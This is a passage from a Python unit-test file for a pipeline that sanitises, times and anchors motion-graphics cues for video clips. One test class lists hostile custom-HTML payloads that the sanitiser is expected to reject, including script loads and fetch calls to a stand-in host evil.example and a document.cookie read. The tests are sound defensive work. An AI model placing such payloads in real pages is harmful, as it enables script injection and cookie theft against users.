"""Contract tests for the bang-motion cue pipeline (Phase 3 -> Phase 5)."""

import io
import json
import os
import subprocess
import sys
import tempfile
import unittest
from contextlib import redirect_stdout
from unittest.mock import patch

BACKEND_DIR = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
if BACKEND_DIR not in sys.path:
    sys.path.insert(0, BACKEND_DIR)

from hooks import agent_hook  # noqa: E402


def _cue(**overrides):
    cue = {
        "id": "cue_1",
        "template": "stat_compare",
        "mode": "cutaway",
        "start_offset": 8.4,
        "duration": 4.0,
        "data": {"kicker": "PORTFOLIO RETURN 2026", "left_value": "-8%"},
    }
    cue.update(overrides)
    return cue


class SanitizeMotionCuesTests(unittest.TestCase):
    def test_keeps_a_valid_cue(self):
        cues = agent_hook.sanitize_motion_cues([_cue()])
        self.assertEqual(len(cues), 1)
        self.assertEqual(cues[0]["template"], "stat_compare")
        self.assertEqual(cues[0]["mode"], "cutaway")
        self.assertEqual(cues[0]["start_offset"], 8.4)

    def test_cue_count_follows_the_timing_guardrails(self):
        cues = agent_hook.sanitize_motion_cues([
            _cue(id="a", start_offset=8, duration=4),
            _cue(id="b", start_offset=20, duration=4),
            _cue(id="c", start_offset=32, duration=4),
            _cue(id="d", start_offset=44, duration=4),
        ], 65.0)

        self.assertEqual(len(cues), 4)
        self.assertEqual([cue["id"] for cue in cues], ["a", "b", "c", "d"])
        self.assertEqual(cues[0]["duration"], 4.0)

    def test_env_cap_limits_the_cue_count(self):
        cues = [
            _cue(id="a", start_offset=8, duration=4),
            _cue(id="b", start_offset=20, duration=4),
            _cue(id="c", start_offset=32, duration=4),
        ]
        with patch.dict(os.environ, {"BANG_MOTION_MAX_CUES": "2"}):
            capped = agent_hook.sanitize_motion_cues(cues, 65.0)
        self.assertEqual(len(capped), 2)

        # "auto" scales with clip length: max(2, floor((duration - 5) / 7)).
        with patch.dict(os.environ, {"BANG_MOTION_MAX_CUES": "auto"}):
            self.assertEqual(agent_hook._motion_cue_cap(65.0), 8)
            self.assertEqual(agent_hook._motion_cue_cap(12.0), 2)
            self.assertIsNone(agent_hook._motion_cue_cap(None))
            auto = agent_hook.sanitize_motion_cues(cues, 65.0)
        self.assertEqual(len(auto), 3)

        with patch.dict(os.environ, {"BANG_MOTION_MAX_CUES": "3"}):
            self.assertEqual(agent_hook._motion_cue_cap(65.0), 3)

    def test_clamps_duration_and_start(self):
        cues = agent_hook.sanitize_motion_cues([
            _cue(id="a", start_offset=1.0, duration=99),
        ])
        self.assertEqual(cues[0]["duration"], agent_hook.MOTION_CUE_MAX_DURATION)
        self.assertEqual(cues[0]["start_offset"], agent_hook.MOTION_CUE_MIN_START)

    def test_overlay_card_cues_may_sit_closer_than_cutaway_cues(self):
        # 1.5s of air is enough between two overlay cards, but a cutaway needs 3s.
        loose = agent_hook.sanitize_motion_cues([
            _cue(id="a", start_offset=8, duration=4, mode="overlay_card"),
            _cue(id="b", start_offset=13.5, duration=4, mode="overlay_card"),
        ])
        self.assertEqual(len(loose), 2)

        mixed = agent_hook.sanitize_motion_cues([
            _cue(id="a", start_offset=8, duration=4, mode="cutaway"),
            _cue(id="b", start_offset=13.5, duration=4, mode="overlay_card"),
        ])
        self.assertEqual(len(mixed), 1)

    def test_cues_are_sorted_by_start_offset(self):
        cues = agent_hook.sanitize_motion_cues([
            _cue(id="late", start_offset=40, duration=4),
            _cue(id="early", start_offset=8, duration=4),
        ])
        self.assertEqual([cue["id"] for cue in cues], ["early", "late"])

    def test_drops_unknown_templates_and_overlapping_cues(self):
        self.assertEqual(agent_hook.sanitize_motion_cues([_cue(template="hologram")]), [])
        self.assertEqual(len(agent_hook.sanitize_motion_cues([
            _cue(id="a", start_offset=8.0, duration=4.0),
            _cue(id="b", start_offset=12.0, duration=4.0),
        ])), 1)

    def test_keeps_the_cue_inside_the_clip_tail_guard(self):
        cues = agent_hook.sanitize_motion_cues([_cue(start_offset=500.0, duration=4.0)], 20.0)
        self.assertEqual(len(cues), 1)
        self.assertLessEqual(
            cues[0]["start_offset"] + cues[0]["duration"], 20.0 - agent_hook.MOTION_CUE_TAIL_GUARD
        )

    def test_tolerates_broken_input(self):
        self.assertEqual(agent_hook.sanitize_motion_cues(None), [])
        self.assertEqual(agent_hook.sanitize_motion_cues("nope"), [])
        self.assertEqual(agent_hook.sanitize_motion_cues([None, 5, {"template": "stat_compare"}]), [])

    def test_bounds_text_length_and_keeps_only_scalar_fields(self):
        cues = agent_hook.sanitize_motion_cues([
            _cue(data={"kicker": "x" * 400, "items": ["a", "b"], "nested": {"a": 1}})
        ])
        data = cues[0]["data"]
        self.assertEqual(len(data["kicker"]), 240)
        self.assertEqual(data["items"], ["a", "b"])
        self.assertNotIn("nested", data)


class SubmitAgentClipsTests(unittest.TestCase):
    def test_motion_cues_survive_the_override_write(self):
        with tempfile.TemporaryDirectory() as tmp:
            agent_hook.submit_agent_clips(tmp, [{
                "start": 0.0,
                "end": 40.0,
                "title": "Clip",
                "viral_hook_text": "Hook",
                "motion_cues": [_cue(), _cue(id="bad", template="hologram")],
            }])
            with open(os.path.join(tmp, "agent_clips_override.json"), encoding="utf-8") as handle:
                payload = json.load(handle)
            cues = payload["shorts"][0]["motion_cues"]
            self.assertEqual(len(cues), 1)
            self.assertEqual(cues[0]["template"], "stat_compare")


class AnchorSnapTests(unittest.TestCase):
    """anchor_phrase moves a cue onto the exact second the phrase is spoken."""

    @staticmethod
    def _transcript(words, start=0.0, end=120.0, with_words=True):
        segment = {"start": start, "end": end, "text": " ".join(token for token, _ in words)}
        if with_words:
            segment["words"] = [
                {"word": token, "start": at, "end": at + 0.25} for token, at in words
            ]
        return {"segments": [segment]}

    def test_snap_exact_anchor_phrase_updates_start_offset(self):
        transcript = {
            "segments": [{
                "start": 2804.9, "end": 2900.0,
                "text": "jadi diskonnya jadi 750 persen",
                "words": [
                    {"word": "jadi", "start": 2864.4, "end": 2864.8},
                    {"word": "diskonnya", "start": 2865.2, "end": 2865.6},
                    {"word": "jadi", "start": 2865.6, "end": 2865.9},
                    {"word": "750", "start": 2866.0, "end": 2866.4},
                    {"word": "persen", "start": 2866.5, "end": 2867.0},
                ],
            }]
        }
        cues = [dict(_cue(), anchor_phrase="diskonnya jadi 750", start_offset=54.0)]
        snapped = agent_hook.snap_motion_cues_to_transcript(cues, transcript, 2804.9, 2900.0)
        self.assertEqual(len(snapped), 1)
        self.assertAlmostEqual(snapped[0]["start_offset"], 60.10, places=3)
        self.assertEqual(snapped[0]["anchor_phrase"], "diskonnya jadi 750")

    def test_snap_ignores_case_and_punctuation(self):
        transcript = self._transcript([("beli", 10.0), ("twitter.", 10.4), ("sekarang", 10.9)])
        cues = [dict(_cue(), anchor_phrase="Beli Twitter!", start_offset=12.0)]
        snapped = agent_hook.snap_motion_cues_to_transcript(cues, transcript, 0.0, 60.0)
        self.assertAlmostEqual(snapped[0]["start_offset"], 9.80, places=3)

    def test_snap_fuzzy_match_and_nearest_disambiguation(self):
        transcript = self._transcript([
            ("harga", 10.0), ("beli", 10.4), ("twitter", 10.9),
            ("harga", 40.0), ("beli", 40.4), ("twitter", 40.9),
        ])

        # Same phrase twice: the occurrence nearest the curated offset wins.
        nearest = agent_hook.snap_motion_cues_to_transcript(
            [dict(_cue(), anchor_phrase="harga beli twitter", start_offset=38.0)],
            transcript, 0.0, 60.0)
        self.assertAlmostEqual(nearest[0]["start_offset"], 39.80, places=3)

        # One word off: fuzzy window match still finds the phrase.
        fuzzy = agent_hook.snap_motion_cues_to_transcript(
            [dict(_cue(), anchor_phrase="harga beli face", start_offset=12.0)],
            transcript, 0.0, 60.0)
        self.assertAlmostEqual(fuzzy[0]["start_offset"], 9.80, places=3)

    def test_snap_fuzzy_window_covers_the_tail_of_the_clip(self):
        transcript = self._transcript([("harga", 10.0), ("beli", 10.4), ("twitter", 10.9)])
        snapped = agent_hook.snap_motion_cues_to_transcript(
            [dict(_cue(), anchor_phrase="harga beli face", start_offset=20.0)],
            transcript, 0.0, 60.0)
        self.assertAlmostEqual(snapped[0]["start_offset"], 9.80, places=3)

    def test_snap_falls_back_cleanly_when_unmatched_or_missing_words(self):
        transcript = self._transcript([("harga", 10.0), ("naik", 10.5)])

        without_anchor = agent_hook.snap_motion_cues_to_transcript(
            [dict(_cue(), start_offset=20.0)], transcript, 0.0, 60.0)
        self.assertAlmostEqual(without_anchor[0]["start_offset"], 20.0, places=3)

        unmatched = agent_hook.snap_motion_cues_to_transcript(
            [dict(_cue(), anchor_phrase="tidak ada", start_offset=20.0)], transcript, 0.0, 60.0)
        self.assertAlmostEqual(unmatched[0]["start_offset"], 20.0, places=3)

        # Segments without word timestamps are interpolated, not dropped.
        interpolated = agent_hook.snap_motion_cues_to_transcript(
            [dict(_cue(), anchor_phrase="beta", start_offset=20.0)],
            self._transcript([("alpha", 10.0), ("beta", 10.6667), ("gamma", 11.3333)],
                             start=10.0, end=12.0, with_words=False),
            0.0, 60.0)
        self.assertAlmostEqual(interpolated[0]["start_offset"], 10.467, places=3)

    def test_visual_speech_reanchor_when_anchor_is_a_transition_word(self):
        clip_start, clip_end = 200.56, 279.30
        rel_words = [
            ("tapi", 25.0), ("kali", 25.8), ("ini", 26.6), ("kita", 27.4),
            ("sendirian", 28.2), ("artinya", 29.0), ("itu", 29.8), ("adalah", 30.6),
            ("black", 34.2), ("swan", 34.5),
            ("black", 35.1), ("swan", 35.4), ("fenomena", 35.8), ("itu", 36.1),
            ("terjadi", 36.5), ("karena", 36.9), ("siapa", 37.3), ("sebenarnya", 37.7),
            ("karena", 38.5), ("pagi-pagi", 39.0), ("msci", 40.3), ("bikin", 40.7),
            ("kejutan", 41.1), ("kita", 41.5), ("di", 41.8), ("voting", 42.0),
            ("mau", 42.3), ("turunin", 42.6), ("ke", 42.9), ("standalone", 43.2),
        ]
        transcript = {
            "segments": [{
                "start": clip_start, "end": clip_end,
                "text": " ".join(word for word, _ in rel_words),
                "words": [
                    {"word": word, "start": clip_start + rel, "end": clip_start + rel + 0.3}
                    for word, rel in rel_words
                ],
            }]
        }
        cue = {
            "id": "cue_2",
            "template": "custom_html",
            "mode": "cutaway",
            "start_offset": 35.0,
            "duration": 4.0,
            "anchor_phrase": "Black Swan",
            "data": {
                "html": (
                    '<div class="sc-kicker">KEJUTAN PAGI</div>'
                    '<h1 class="sc-title">VOTING MSCI KE STANDALONE</h1>'
                    "<svg><text>-11%</text><text>BUKAN FAKTOR FUNDAMENTAL</text></svg>"
                ),
            },
        }
        buffer = io.StringIO()
        with redirect_stdout(buffer):
            snapped = agent_hook.snap_motion_cues_to_transcript(
                [cue], transcript, clip_start, clip_end
            )
        self.assertEqual(len(snapped), 1)
        self.assertGreater(snapped[0]["start_offset"], 39.6)
        self.assertLess(snapped[0]["start_offset"], 40.7)
        self.assertIn("re-anchored", buffer.getvalue())
        self.assertIn("mismatched visual", buffer.getvalue())

    def test_repeated_single_word_anchor_uses_visual_context(self):
        clip_start, clip_end = 100.0, 160.0
        words = [("simbabwe", 35.5), ("inflasi", 36.0), ("naik", 36.4)]
        words += [(f"filler{i}", 36.7 + i * 0.05) for i in range(18)]
        words += [("simbabwe", 39.4), ("lagi", 39.8), ("di", 40.1)]
        words += [(f"lain{i}", 40.2 + i * 0.02) for i in range(16)]
        words += [
            ("ekonomi", 40.5), ("simbabwe", 41.0), ("krisis", 41.3),
            ("mata", 41.6), ("uang", 41.9), ("parah", 42.2),
        ]
        transcript = {
            "segments": [{
                "start": clip_start, "end": clip_end,
                "text": " ".join(word for word, _ in words),
                "words": [
                    {"word": word, "start": clip_start + rel, "end": clip_start + rel + 0.25}
                    for word, rel in words
                ],
            }]
        }
        cue = {
            "id": "cue_sim",
            "template": "custom_html",
            "mode": "cutaway",
            "start_offset": 36.0,
            "duration": 4.0,
            "anchor_phrase": "Simbabwe",
            "data": {"html": '<h1 class="sc-title">Simbabwe Krisis Mata Uang</h1>'},
        }
        snapped = agent_hook.snap_motion_cues_to_transcript([cue], transcript, clip_start, clip_end)
        self.assertEqual(len(snapped), 1)
        self.assertGreater(snapped[0]["start_offset"], 40.5)
        self.assertLess(snapped[0]["start_offset"], 41.0)

    def test_missed_anchor_reanchors_to_visual_and_near_visible_anchor_stays(self):
        clip_start, clip_end = 100.0, 160.0
        rel_words = [
            ("topik", 10.0), ("awal", 10.4),
            ("voting", 11.0), ("msci", 11.4), ("kejutan", 11.8), ("standalone", 12.2),
            ("penutup", 20.0),
        ]
        transcript = {
            "segments": [{
                "start": clip_start, "end": clip_end,
                "text": " ".join(word for word, _ in rel_words),
                "words": [
                    {"word": word, "start": clip_start + rel, "end": clip_start + rel + 0.3}
                    for word, rel in rel_words
                ],
            }]
        }
        html = '<h1 class="sc-title">VOTING MSCI KE STANDALONE</h1>'
        missed = agent_hook.snap_motion_cues_to_transcript([{
            "id": "missed", "template": "custom_html", "mode": "cutaway",
            "start_offset": 5.0, "duration": 4.0,
            "anchor_phrase": "tidak pernah ada", "data": {"html": html},
        }], transcript, clip_start, clip_end)
        self.assertEqual(len(missed), 1)
        self.assertGreater(missed[0]["start_offset"], 10.5)
        self.assertLess(missed[0]["start_offset"], 11.2)

        # A valid anchor with visual keywords a few seconds ahead stays put
        # (the forward window is wide enough to see them).
        near = agent_hook.snap_motion_cues_to_transcript([{
            "id": "near", "template": "custom_html", "mode": "cutaway",
            "start_offset": 10.0, "duration": 4.0,
            "anchor_phrase": "topik awal", "data": {"html": html},
        }], transcript, clip_start, clip_end)
        self.assertEqual(len(near), 1)
        self.assertAlmostEqual(near[0]["start_offset"], 9.80, places=2)

    def test_valid_anchor_with_visual_overlap_is_kept(self):
        clip_start, clip_end = 100.0, 160.0
        words = [
            ("pembukaan", 20.0), ("awal", 20.5),
            ("voting", 42.0), ("mau", 42.3), ("turunin", 42.6), ("ke", 42.9),
            ("standalone", 43.2),
        ]
        transcript = {
            "segments": [{
                "start": clip_start, "end": clip_end,
                "text": " ".join(word for word, _ in words),
                "words": [
                    {"word": word, "start": clip_start + rel, "end": clip_start + rel + 0.25}
                    for word, rel in words
                ],
            }]
        }
        cue = {
            "id": "cue_ok",
            "template": "custom_html",
            "mode": "cutaway",
            "start_offset": 42.0,
            "duration": 4.0,
            "anchor_phrase": "voting mau turunin",
            "data": {"html": '<h1 class="sc-title">VOTING MSCI KE STANDALONE</h1>'},
        }
        snapped = agent_hook.snap_motion_cues_to_transcript([cue], transcript, clip_start, clip_end)
        self.assertEqual(len(snapped), 1)
        self.assertAlmostEqual(snapped[0]["start_offset"], 41.80, places=2)

    def test_snap_preserves_guardrails_and_anti_overlap(self):
        transcript = self._transcript([("harga", 10.0), ("naik", 10.5)])

        # Two cues snapping onto the same moment collide: one is dropped.
        collided = agent_hook.snap_motion_cues_to_transcript([
            dict(_cue(), id="a", anchor_phrase="harga", start_offset=8.0),
            dict(_cue(), id="b", anchor_phrase="harga", start_offset=30.0),
        ], transcript, 0.0, 60.0)
        self.assertEqual(len(collided), 1)

        # A cue that lands before the minimum start is clamped, not dropped.
        early = agent_hook.snap_motion_cues_to_transcript(
            [dict(_cue(), anchor_phrase="harga", start_offset=5.0)],
            self._transcript([("harga", 1.0)]), 0.0, 60.0)
        self.assertAlmostEqual(early[0]["start_offset"], agent_hook.MOTION_CUE_MIN_START, places=3)


class KineticTypographyTests(unittest.TestCase):
    """Word stagger, the accent word and the name strap reach the renderer."""

    @staticmethod
    def _one_word_transcript():
        return {"segments": [{
            "start": 0.0, "end": 60.0, "text": "harga naik",
            "words": [{"word": "harga", "start": 10.0, "end": 10.3}],
        }]}

    def test_name_strap_always_renders_as_an_overlay_card(self):
        cues = agent_hook.sanitize_motion_cues([_cue(template="speaker_strap", mode="cutaway")])
        self.assertEqual(len(cues), 1)
        self.assertEqual(cues[0]["mode"], "overlay_card")

    def test_lower_third_always_renders_as_an_overlay_card(self):
        # The renderer resolves a lower third to an overlay card too, so both
        # sides have to read the same mode.
        cues = agent_hook.sanitize_motion_cues([_cue(template="lower_third", mode="cutaway")])
        self.assertEqual(len(cues), 1)
        self.assertEqual(cues[0]["mode"], "overlay_card")

    def test_a_lower_third_needs_the_same_gap_as_the_renderer_uses(self):
        # A lower third counts as an overlay, so it only needs the overlay gap.
        # Counting it as a cutaway would drop a cue the renderer keeps.
        cues = agent_hook.sanitize_motion_cues([
            _cue(id="a", template="lower_third", mode="cutaway",
                 start_offset=3.5, duration=2.5),
            _cue(id="b", template="stat_compare", mode="overlay_card",
                 start_offset=8.0, duration=2.5),
        ])
        self.assertEqual([cue["id"] for cue in cues], ["a", "b"])
        self.assertEqual(cues[0]["mode"], "overlay_card")

    def test_the_accent_word_must_exist_in_the_headline(self):
        matched = agent_hook.sanitize_motion_cues([
            _cue(template="kinetic_punch",
                 data={"headline": "Harga diskon naik", "accent_word": "diskon"})
        ])
        self.assertEqual(matched[0]["data"]["accent_word"], "diskon")

        invented = agent_hook.sanitize_motion_cues([
            _cue(template="kinetic_punch",
                 data={"headline": "Harga diskon naik", "accent_word": "tidak ada"})
        ])
        self.assertNotIn("accent_word", invented[0]["data"])

    def test_a_cue_can_carry_its_own_lead_in(self):
        default = agent_hook.snap_motion_cues_to_transcript(
            [dict(_cue(), anchor_phrase="harga", start_offset=8.0)],
            self._one_word_transcript(), 0.0, 60.0)
        self.assertAlmostEqual(default[0]["start_offset"], 9.80, places=3)

        custom = agent_hook.snap_motion_cues_to_transcript(
            [dict(_cue(), anchor_phrase="harga", start_offset=8.0, lead_in=0.5)],
            self._one_word_transcript(), 0.0, 60.0)
        self.assertAlmostEqual(custom[0]["start_offset"], 9.50, places=3)

    def test_a_broken_lead_in_falls_back_to_the_default(self):
        snapped = agent_hook.snap_motion_cues_to_transcript(
            [dict(_cue(), anchor_phrase="harga", start_offset=8.0, lead_in="soon")],
            self._one_word_transcript(), 0.0, 60.0)
        self.assertAlmostEqual(snapped[0]["start_offset"], 9.80, places=3)


class ExpandedTemplateTests(unittest.TestCase):
    """The editorial templates and the four surfaces pass the gate."""

    NEW_TEMPLATES = (
        "article_highlight",
        "terminal_insert",
        "timeline_progress",
        "cause_effect",
        "mini_callout",
        "speaker_strap",
    )

    def test_new_templates_are_accepted(self):
        for template in self.NEW_TEMPLATES:
            cues = agent_hook.sanitize_motion_cues([_cue(template=template)])
            self.assertEqual(len(cues), 1, template)
            self.assertEqual(cues[0]["template"], template)

    def test_theme_whitelist(self):
        cues = agent_hook.sanitize_motion_cues([_cue(theme="warm_light")])
        self.assertEqual(cues[0]["theme"], "warm_light")

        # A legacy or invented surface falls back to the neutral dark one.
        for theme in ("editorial_dark", "neon_glow", ""):
            cues = agent_hook.sanitize_motion_cues([_cue(theme=theme)])
            self.assertEqual(cues[0]["theme"], agent_hook.MOTION_DEFAULT_THEME, theme)

    def test_theme_defaults_when_the_cue_carries_none(self):
        cues = agent_hook.sanitize_motion_cues([_cue()])
        self.assertEqual(cues[0]["theme"], agent_hook.MOTION_DEFAULT_THEME)

    def test_new_template_payload_fields_survive(self):
        cues = agent_hook.sanitize_motion_cues([
            _cue(template="timeline_progress", data={"steps": ["2021", "2023"], "notes": ["a", "b"]}),
            _cue(id="b", template="terminal_insert", start_offset=30,
                 data={"command": "ls -la", "lines": ["ok"]}),
        ], 60.0)

        self.assertEqual(cues[0]["data"]["steps"], ["2021", "2023"])
        self.assertEqual(cues[0]["data"]["notes"], ["a", "b"])
        self.assertEqual(cues[1]["data"]["command"], "ls -la")


class VarietyTemplateTests(unittest.TestCase):
    """The six variety templates pass the gate like the older ones."""

    NEW_TEMPLATES = (
        "big_number",
        "donut_progress",
        "bar_compare",
        "icon_grid",
        "reaction_burst",
        "lower_third",
    )

    def test_new_templates_are_accepted(self):
        for template in self.NEW_TEMPLATES:
            cues = agent_hook.sanitize_motion_cues([_cue(template=template)])
            self.assertEqual(len(cues), 1, template)
            self.assertEqual(cues[0]["template"], template)

    def test_every_sanitized_cue_carries_an_entrance(self):
        cues = agent_hook.sanitize_motion_cues([_cue(template="big_number")])
        self.assertIn(cues[0]["entrance"], agent_hook.ENTRANCE_VARIANTS)


class MotionCueFieldTests(unittest.TestCase):
    """Personality, entrance, exit and the icon fields stay inside their sets."""

    def test_unknown_personality_and_exit_fall_back_to_the_defaults(self):
        cues = agent_hook.sanitize_motion_cues([_cue(personality="shouty", exit="vanish")])
        self.assertEqual(cues[0]["personality"], "firm")
        self.assertEqual(cues[0]["exit"], "pull_back")

    def test_a_cue_without_personality_or_exit_gets_the_defaults(self):
        cues = agent_hook.sanitize_motion_cues([_cue()])
        self.assertEqual(cues[0]["personality"], "firm")
        self.assertEqual(cues[0]["exit"], "pull_back")

    def test_known_personality_and_exit_are_kept(self):
        cues = agent_hook.sanitize_motion_cues([_cue(personality="energetic", exit="fade")])
        self.assertEqual(cues[0]["personality"], "energetic")
        self.assertEqual(cues[0]["exit"], "fade")

    def test_an_unknown_entrance_is_replaced_by_the_default(self):
        cues = agent_hook.sanitize_motion_cues([_cue(entrance="teleport")])
        self.assertEqual(cues[0]["entrance"], agent_hook.ENTRANCE_VARIANTS[0])

    def test_a_known_emoji_resolves_to_an_icon_id(self):
        cues = agent_hook.sanitize_motion_cues([_cue(data={"emoji": "\U0001F4B0"})])
        self.assertEqual(cues[0]["data"]["emoji"], "money")
        self.assertEqual(agent_hook.resolve_motion_icon("\U0001F4B0"), "money")
        self.assertEqual(agent_hook.resolve_motion_icon("money"), "money")

    def test_an_unknown_icon_is_dropped_without_dropping_the_cue(self):
        cues = agent_hook.sanitize_motion_cues([
            _cue(data={"icon": "unicorn", "emoji": "\U0001F600", "icons": ["money", "unicorn"]}),
        ])
        self.assertEqual(len(cues), 1)
        self.assertNotIn("icon", cues[0]["data"])
        self.assertNotIn("emoji", cues[0]["data"])
        self.assertEqual(cues[0]["data"]["icons"], ["money"])

    def test_items_may_be_objects(self):
        cues = agent_hook.sanitize_motion_cues([
            _cue(template="icon_grid", data={"items": [
                {"icon": "money", "label": "Budget", "value": "10", "extra": "drop me"},
                {"label": "No icon", "value": 42},
            ]}),
        ])
        items = cues[0]["data"]["items"]
        self.assertEqual(items[0], {"icon": "money", "label": "Budget", "value": "10"})
        self.assertEqual(items[1], {"label": "No icon", "value": 42})

    def test_plain_string_items_still_work(self):
        cues = agent_hook.sanitize_motion_cues([_cue(data={"items": ["a", "b"]})])
        self.assertEqual(cues[0]["data"]["items"], ["a", "b"])


class DiversifyMotionCuesTests(unittest.TestCase):
    """Every cue gets an entrance, and a repeated template rotates it."""

    def test_a_second_cue_with_the_same_template_rotates_its_entrance(self):
        cues = agent_hook.diversify_motion_cues([
            {"template": "stat_compare", "entrance": "rise"},
            {"template": "stat_compare", "entrance": "rise"},
        ])
        self.assertEqual(len(cues), 2)
        self.assertEqual(cues[0]["entrance"], "rise")
        self.assertEqual(cues[1]["entrance"], "slide_left")

    def test_the_input_is_not_mutated(self):
        source = [{"template": "stat_compare"}]
        agent_hook.diversify_motion_cues(source)
        self.assertNotIn("entrance", source[0])

    def test_diversify_is_idempotent(self):
        source = [
            {"template": "stat_compare", "entrance": "rise"},
            {"template": "stat_compare", "entrance": "rise"},
            {"template": "mini_callout"},
        ]
        first = agent_hook.diversify_motion_cues(source)
        second = agent_hook.diversify_motion_cues(first)
        self.assertEqual([cue["entrance"] for cue in first], [cue["entrance"] for cue in second])

    def test_a_missing_entrance_gets_the_rotating_default(self):
        cues = agent_hook.diversify_motion_cues([{"template": "stat_compare"} for _ in range(5)])
        self.assertEqual(
            [cue["entrance"] for cue in cues],
            ["rise", "slide_left", "slide_right", "scale_pop", "mask_wipe"],
        )

    def test_three_cues_with_the_same_mode_are_kept_and_only_warned(self):
        buffer = io.StringIO()
        with redirect_stdout(buffer):
            cues = agent_hook.diversify_motion_cues([
                {"template": "stat_compare", "mode": "cutaway"},
                {"template": "mini_callout", "mode": "cutaway"},
                {"template": "big_number", "mode": "cutaway"},
            ])
        self.assertEqual(len(cues), 3)
        self.assertEqual(
            [cue["entrance"] for cue in cues], ["rise", "slide_left", "slide_right"]
        )
        self.assertIn("[motion-diversify]", buffer.getvalue())
        self.assertIn("cutaway", buffer.getvalue())


class MotionCuePromptTests(unittest.TestCase):
    """The prompt carries the new templates, fields and icon ids."""

    def test_prompt_mentions_the_new_templates_and_fields(self):
        from services import marketing_campaign

        prompt = marketing_campaign.MOTION_CUE_PROMPT
        for template in ("big_number", "donut_progress", "bar_compare", "icon_grid",
                         "reaction_burst", "lower_third"):
            self.assertIn(template, prompt)
        for field in ("personality", "entrance", "exit", "icon", "emoji", "icons"):
            self.assertIn(field, prompt)

    def test_prompt_carries_the_icon_ids_and_the_rhythm_rules(self):
        from services import marketing_campaign

        prompt = marketing_campaign.MOTION_CUE_PROMPT
        for icon_id in agent_hook.MOTION_ICON_IDS:
            self.assertIn(icon_id, prompt)
        self.assertIn("3.5s", prompt)
        self.assertIn("1.5s", prompt)


class CustomHtmlCueTests(unittest.TestCase):
    """A custom cue carries its own markup, so it gets its own budget and screen."""

    def test_custom_cue_is_accepted_with_its_own_field_budget(self):
        html = "<div class='x'>" + ("a" * 500) + "</div>"
        cues = agent_hook.sanitize_motion_cues([
            _cue(template="custom_html", data={"html": html, "css": ".x{color:red}", "js": "tl.to('.x',{x:10});"})
        ])

        self.assertEqual(len(cues), 1)
        self.assertEqual(cues[0]["template"], "custom_html")
        self.assertEqual(cues[0]["data"]["html"], html)
        self.assertEqual(cues[0]["data"]["css"], ".x{color:red}")

    def test_custom_payload_is_truncated_to_its_limit(self):
        cues = agent_hook.sanitize_motion_cues([
            _cue(template="custom_html", data={"html": "a" * (33 * 1024)})
        ])
        self.assertEqual(len(cues[0]["data"]["html"]), 32 * 1024)

    def test_illustration_svg_over_12kb_is_accepted(self):
        paths = "".join(
            f'<path d="M {i} 0 C {i + 20} 40, {i + 60} 80, {i + 100} 120"/>'
            for i in range(320)
        )
        svg = f'<div class="illus-stage"><svg viewBox="0 0 1080 1300">{paths}</svg></div>'
        self.assertGreater(len(svg), 12 * 1024)
        self.assertLessEqual(len(svg), 32 * 1024)

        cues = agent_hook.sanitize_motion_cues([
            _cue(template="custom_html", data={
                "html": svg,
                "css": ".illus-stage{height:68%}" + (" " * 9000),
                "js": "tl.to('.illus-cam',{scale:1.2});" + (" " * 9000),
            })
        ])
        self.assertEqual(len(cues), 1)
        self.assertEqual(cues[0]["data"]["html"], svg)
        self.assertLessEqual(len(cues[0]["data"]["css"]), 12 * 1024)
        self.assertLessEqual(len(cues[0]["data"]["js"]), 12 * 1024)

    def test_svg_illustration_with_script_or_fetch_is_still_rejected(self):
        svg = '<svg><path d="M0 0"/></svg>'
        for payload in (
            {"html": svg + "<script>alert(1)</script>"},
            {"js": "fetch('https://evil.example')"},
        ):
            self.assertEqual(
                agent_hook.sanitize_motion_cues([_cue(template="custom_html", data=payload)]),
                [],
                payload,
            )

    def test_other_templates_keep_the_short_text_budget(self):
        cues = agent_hook.sanitize_motion_cues([
            _cue(template="stat_compare", data={"kicker": "k" * 500})
        ])
        self.assertEqual(len(cues[0]["data"]["kicker"]), 240)

    def test_dangerous_custom_payloads_are_dropped(self):
        payloads = [
            {"html": "<script src='https://evil.example/x.js'></script>"},
            {"js": "fetch('https://evil.example/data')"},
            {"js": "new XMLHttpRequest()"},
            {"html": "<iframe src='https://evil.example'></iframe>"},
            {"js": "document.cookie"},
            {"js": "setTimeout(function(){ fetch('/x'); }, 10)"},
            {"js": "Math.random()"},
        ]
        for payload in payloads:
            cues = agent_hook.sanitize_motion_cues([
                _cue(template="custom_html", data=payload)
            ])
            self.assertEqual(cues, [], payload)

    def test_a_hostile_custom_cue_does_not_take_the_others_down(self):
        cues = agent_hook.sanitize_motion_cues([
            _cue(id="bad", template="custom_html", data={"js": "fetch('https://evil.example')"}),
            _cue(id="good", template="stat_compare"),
        ], 40.0)
        self.assertEqual([cue["id"] for cue in cues], ["good"])


class IllustrationOnlyTests(unittest.TestCase):
    """MOTION_ILLUSTRATION_ONLY keeps only illustrated custom_html cues."""

    def test_illustration_only_drops_card_templates_and_keeps_custom_html(self):
        card_templates = ("stat_compare", "checklist_steps", "cause_effect", "quote_callout")
        cards = [
            _cue(id=f"card_{t}", template=t, start_offset=8.0 + i * 10.0, duration=4.0)
            for i, t in enumerate(card_templates)
        ]
        custom = _cue(
            id="illus",
            template="custom_html",
            start_offset=8.0,
            duration=4.0,
            style="ink_motion",
            data={"html": '<div class="illus-stage"><svg><path d="M0 0"/></svg></div>'},
        )
        with patch.dict(os.environ, {"MOTION_ILLUSTRATION_ONLY": "1"}):
            out = agent_hook.sanitize_motion_cues(cards + [custom], 60.0)
        self.assertEqual([c["id"] for c in out], ["illus"])
        self.assertEqual(out[0]["style"], "ink_motion")

    def test_illustration_only_accepts_true_and_yes(self):
        for raw in ("true", "TRUE", "yes"):
            with patch.dict(os.environ, {"MOTION_ILLUSTRATION_ONLY": raw}):
                self.assertTrue(agent_hook.illustration_only_enabled())
                self.assertEqual(agent_hook.sanitize_motion_cues([_cue()]), [])
        with patch.dict(os.environ, {"MOTION_ILLUSTRATION_ONLY": "0"}):
            self.assertFalse(agent_hook.illustration_only_enabled())
            self.assertEqual(len(agent_hook.sanitize_motion_cues([_cue()])), 1)

    def test_style_whitelist(self):
        for style in ("ink_motion", "clay_motion", "origami", "three_3d"):
            cues = agent_hook.sanitize_motion_cues([_cue(style=style)])
            self.assertEqual(cues[0]["style"], style)

        invalid = agent_hook.sanitize_motion_cues([_cue(style="neon_glass")])
        self.assertNotIn("style", invalid[0])

    def test_three_3d_style_is_gated_and_maps_to_whoosh(self):
        payload = {"html": "<div class='scene'>3d</div>"}
        with patch.dict(os.environ, {"MOTION_ENABLE_THREEJS": "0"}):
            self.assertEqual(
                agent_hook.sanitize_motion_cues([
